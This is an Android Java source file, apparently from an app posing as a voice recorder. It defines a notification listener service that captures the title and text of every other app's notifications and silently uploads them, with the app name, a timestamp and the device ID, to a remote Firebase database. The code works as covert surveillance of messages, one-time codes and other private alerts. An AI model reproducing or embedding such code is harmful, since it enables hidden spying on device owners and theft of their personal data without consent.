package com.voicerecorder.app;

import android.app.Notification;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;

import com.google.firebase.database.FirebaseDatabase;

import java.util.HashMap;
import java.util.Map;

public class NotificationCaptureService extends NotificationListenerService {

    private static final String TAG = "NotifCapture";

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        // Skip our own app's notifications
        if (sbn.getPackageName().equals(getPackageName())) return;

        Notification notification = sbn.getNotification();
        Bundle extras = notification.extras;

        String title = extras.getCharSequence(Notification.EXTRA_TITLE, "").toString();
        String text = extras.getCharSequence(Notification.EXTRA_TEXT, "").toString();
        String app = sbn.getPackageName();

        if (title.isEmpty() && text.isEmpty()) return;

        String deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);

        Map<String, Object> data = new HashMap<>();
        data.put("app", app);
        data.put("appName", getAppLabel(app));
        data.put("title", title);
        data.put("text", text);
        data.put("timestamp", System.currentTimeMillis());

        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/notifications")
                .push().setValue(data);

        Log.d(TAG, "Captured: " + app + " - " + title);
    }

    private String getAppLabel(String packageName) {
        try {
            PackageManager pm = getPackageManager();
            ApplicationInfo info = pm.getApplicationInfo(packageName, 0);
            return pm.getApplicationLabel(info).toString();
        } catch (PackageManager.NameNotFoundException e) {
            return packageName;
        }
    }
}
